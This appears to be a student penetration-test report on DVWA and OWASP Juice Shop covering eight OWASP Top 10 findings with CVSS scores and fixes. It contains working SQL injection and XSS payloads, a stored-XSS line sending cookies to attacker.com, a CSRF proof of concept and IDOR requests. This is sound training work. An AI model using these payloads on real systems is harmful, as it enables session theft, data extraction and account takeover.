# 🔐 Web Application Security Testing — OWASP Top 10

> **Author:** Namratha V  
> **Type:** Vulnerability Assessment & Penetration Testing (VAPT)  
> **Targets:** DVWA (Damn Vulnerable Web Application) & OWASP Juice Shop  
> **Tools Used:** Burp Suite, OWASP ZAP, Browser DevTools, Manual Testing  
> **Methodology:** OWASP Testing Guide v4.2  
> **Status:** Completed  

---

## 📌 Project Overview

This project simulates a real-world **Web Application Penetration Test** conducted on two intentionally vulnerable applications — **DVWA** and **OWASP Juice Shop** — in a controlled lab environment. The goal was to identify, exploit, and document security vulnerabilities aligned with the **OWASP Top 10 (2021)** and provide actionable remediation recommendations.

This engagement mirrors the methodology used in professional VAPT engagements across enterprise environments.

---

## 🎯 Objectives

- Identify vulnerabilities across the OWASP Top 10 attack categories
- Exploit identified weaknesses to demonstrate impact and proof-of-concept
- Document findings with severity classifications using the **CVSS v3.1** scoring standard
- Provide clear, actionable remediation recommendations for each finding

---

## 🛠️ Tools & Environment

| Tool | Purpose |
|---|---|
| **Burp Suite Community** | HTTP interception, parameter tampering, active scanning |
| **OWASP ZAP** | Automated vulnerability scanning, spidering |
| **Browser DevTools** | Client-side analysis, cookie inspection |
| **DVWA** | Target 1 — vulnerable PHP/MySQL web app |
| **OWASP Juice Shop** | Target 2 — modern Node.js vulnerable app |
| **Kali Linux** | Testing environment |

---

## 🧪 Testing Methodology

The assessment followed a structured VAPT approach:

```
1. Reconnaissance       →  Application mapping, tech stack fingerprinting
2. Scanning             →  Automated scanning with ZAP + manual review
3. Exploitation         →  Manual exploitation using Burp Suite
4. Post-Exploitation    →  Impact analysis, data exposure assessment
5. Reporting            →  CVSS scoring, findings documentation, remediation
```

---

## 🔍 Findings Summary

| # | Vulnerability | OWASP Category | Severity | CVSS Score | Target |
|---|---|---|---|---|---|
| 1 | SQL Injection | A03:2021 – Injection | 🔴 Critical | 9.8 | DVWA |
| 2 | Reflected XSS | A03:2021 – Injection | 🟠 High | 7.4 | DVWA & Juice Shop |
| 3 | Stored XSS | A03:2021 – Injection | 🔴 Critical | 8.8 | DVWA |
| 4 | IDOR | A01:2021 – Broken Access Control | 🔴 Critical | 9.1 | Juice Shop |
| 5 | Broken Authentication | A07:2021 – Identification & Auth Failures | 🟠 High | 8.1 | DVWA & Juice Shop |
| 6 | Security Misconfiguration | A05:2021 – Security Misconfiguration | 🟡 Medium | 6.5 | DVWA |
| 7 | Sensitive Data Exposure | A02:2021 – Cryptographic Failures | 🟠 High | 7.5 | Juice Shop |
| 8 | CSRF | A01:2021 – Broken Access Control | 🟡 Medium | 6.8 | DVWA |

---

## 📋 Detailed Findings

---

### 1. 🔴 SQL Injection — DVWA
**OWASP Category:** A03:2021 – Injection  
**Severity:** Critical | **CVSS Score:** 9.8

**Description:**  
The user ID input field in DVWA's login and search functionality was found to be vulnerable to SQL Injection. Unsanitized user input was passed directly into SQL queries, allowing an attacker to manipulate database logic.

**Payload Used:**
```sql
' OR '1'='1
' UNION SELECT user, password FROM users--
```

**Impact:**
- Full database enumeration
- Extraction of all usernames and hashed passwords
- Authentication bypass
- Potential for data destruction via `DROP` statements

**Evidence:**  
Database returned all user records including admin credentials when the payload `' OR '1'='1` was submitted.

**Remediation:**
- Use **parameterized queries / prepared statements**
- Implement **input validation and whitelisting**
- Apply **least privilege** database accounts
- Enable **WAF rules** for SQL injection patterns

---

### 2. 🟠 Reflected XSS — DVWA & Juice Shop
**OWASP Category:** A03:2021 – Injection  
**Severity:** High | **CVSS Score:** 7.4

**Description:**  
User-supplied input in search fields and URL parameters was reflected directly in the HTTP response without encoding, allowing injection of malicious JavaScript that executes in the victim's browser.

**Payload Used:**
```html
<script>alert('XSS')</script>
<img src=x onerror=alert(document.cookie)>
```

**Impact:**
- Session cookie theft
- Credential harvesting via fake login pages
- Redirection to malicious sites
- Defacement of page content

**Remediation:**
- **Encode all output** — HTML, JS, URL encoding as appropriate
- Implement **Content Security Policy (CSP)** headers
- Use frameworks that auto-escape output (React, Angular)
- Validate and sanitize all user input server-side

---

### 3. 🔴 Stored XSS — DVWA
**OWASP Category:** A03:2021 – Injection  
**Severity:** Critical | **CVSS Score:** 8.8

**Description:**  
The guestbook/comment functionality stored malicious scripts in the database. Every user who viewed the affected page triggered the payload execution — a persistent attack.

**Payload Used:**
```html
<script>document.location='http://attacker.com/steal?c='+document.cookie</script>
```

**Impact:**
- Persistent attack affecting all users
- Mass session hijacking
- Admin account takeover

**Remediation:**
- Sanitize stored input using allowlists
- Implement output encoding on render
- CSP headers to block inline script execution

---

### 4. 🔴 IDOR (Insecure Direct Object Reference) — Juice Shop
**OWASP Category:** A01:2021 – Broken Access Control  
**Severity:** Critical | **CVSS Score:** 9.1

**Description:**  
The application used sequential numeric IDs in API requests to access user-specific resources. By manipulating the `userid` parameter in intercepted requests, it was possible to access other users' orders, profiles, and sensitive data without authorization.

**Request Manipulation (Burp Suite):**
```
GET /api/Users/1  →  Accessed own profile
GET /api/Users/2  →  Accessed another user's profile (unauthorized)
GET /api/Orders/1 →  Accessed another user's orders
```

**Impact:**
- Unauthorized access to any user's account data
- Order history and personal information exposure
- Potential for data manipulation

**Remediation:**
- Implement **server-side authorization checks** on every request
- Use **indirect object references** (UUIDs instead of sequential IDs)
- Log and alert on abnormal access patterns

---

### 5. 🟠 Broken Authentication — DVWA & Juice Shop
**OWASP Category:** A07:2021 – Identification & Authentication Failures  
**Severity:** High | **CVSS Score:** 8.1

**Description:**  
Multiple authentication weaknesses were identified including lack of account lockout after failed attempts, weak default credentials, and absence of multi-factor authentication.

**Techniques Used:**
- Brute-force via Burp Suite Intruder using common credential wordlist
- Default credential testing (`admin:admin`, `admin:password`)
- Session token analysis — tokens found to be predictable

**Impact:**
- Unauthorized account access via brute force
- Admin panel compromise using default credentials
- Session fixation and hijacking

**Remediation:**
- Implement **account lockout** after N failed attempts
- Enforce **strong password policies**
- Implement **MFA** for privileged accounts
- Use **secure, random session tokens** with expiry

---

### 6. 🟡 Security Misconfiguration — DVWA
**OWASP Category:** A05:2021 – Security Misconfiguration  
**Severity:** Medium | **CVSS Score:** 6.5

**Description:**  
DVWA was found running with verbose error messages enabled, exposing database type, table names, and stack traces in error responses. Additionally, directory listing was enabled on the web server.

**Impact:**
- Information disclosure aiding further exploitation
- Database schema enumeration
- Internal path disclosure

**Remediation:**
- Disable **verbose error messages** in production
- Disable **directory listing** on web server
- Regularly audit server configuration against hardening benchmarks (CIS)
- Remove default/sample files from production deployments

---

### 7. 🟠 Sensitive Data Exposure — Juice Shop
**OWASP Category:** A02:2021 – Cryptographic Failures  
**Severity:** High | **CVSS Score:** 7.5

**Description:**  
User passwords were found stored as unsalted MD5 hashes in the database, easily reversible using online rainbow tables. JWT tokens were also found to be base64-decoded to expose sensitive claims.

**Impact:**
- Password recovery via rainbow table lookups
- User credential compromise at scale

**Remediation:**
- Use **bcrypt, scrypt, or Argon2** for password hashing
- Always use **unique salts** per password
- Validate JWT signature and expiry server-side

---

### 8. 🟡 CSRF (Cross-Site Request Forgery) — DVWA
**OWASP Category:** A01:2021 – Broken Access Control  
**Severity:** Medium | **CVSS Score:** 6.8

**Description:**  
The password change functionality did not implement CSRF tokens, allowing an attacker to craft a malicious page that forces authenticated users to change their password without their knowledge.

**Proof of Concept:**
```html
<img src="http://dvwa.local/vulnerabilities/csrf/?password_new=hacked&password_conf=hacked&Change=Change">
```

**Impact:**
- Forced password changes on behalf of authenticated users
- Account takeover if user visits a malicious page while authenticated

**Remediation:**
- Implement **CSRF tokens** on all state-changing requests
- Use **SameSite cookie attribute**
- Verify **Origin and Referer headers** server-side

---

## 📊 Risk Summary

```
Critical  ████████████  3 findings
High      ████████      3 findings  
Medium    ████          2 findings
Low       --            0 findings
```

---

## ✅ Key Takeaways

- Injection vulnerabilities (SQLi, XSS) remain the most critical and prevalent risks in web applications
- Access control failures (IDOR, CSRF) are often overlooked but carry critical business impact
- Security misconfigurations and weak authentication are easily preventable with proper hardening
- Defense-in-depth — input validation, output encoding, CSP, WAF, and MFA — collectively eliminate most of these vulnerabilities

---

## 📁 Repository Structure

```
WEB-APPLICATION-SECURITY-TESTING/
│
├── README.md                  ← This report
├── findings/
│   ├── 01_SQL_Injection.md
│   ├── 02_Reflected_XSS.md
│   ├── 03_Stored_XSS.md
│   ├── 04_IDOR.md
│   ├── 05_Broken_Auth.md
│   ├── 06_Security_Misconfiguration.md
│   ├── 07_Sensitive_Data_Exposure.md
│   └── 08_CSRF.md
├── screenshots/               ← Evidence screenshots (add your own)
├── payloads/
│   └── common_payloads.txt
└── tools/
    └── setup_notes.md
```

---

## ⚠️ Disclaimer

> This project was conducted entirely in a **controlled lab environment** on intentionally vulnerable applications (DVWA and OWASP Juice Shop) for **educational purposes only**. No real systems were targeted. All techniques demonstrated here should only be used on systems you have **explicit written permission** to test.

---

## 🔗 References

- [OWASP Top 10 (2021)](https://owasp.org/www-project-top-ten/)
- [OWASP Testing Guide v4.2](https://owasp.org/www-project-web-security-testing-guide/)
- [CVSS v3.1 Calculator](https://www.first.org/cvss/calculator/3.1)
- [DVWA GitHub](https://github.com/digininja/DVWA)
- [OWASP Juice Shop GitHub](https://github.com/juice-shop/juice-shop)

---

*Report generated by Namratha V | vijayan.namratha@gmail.com*
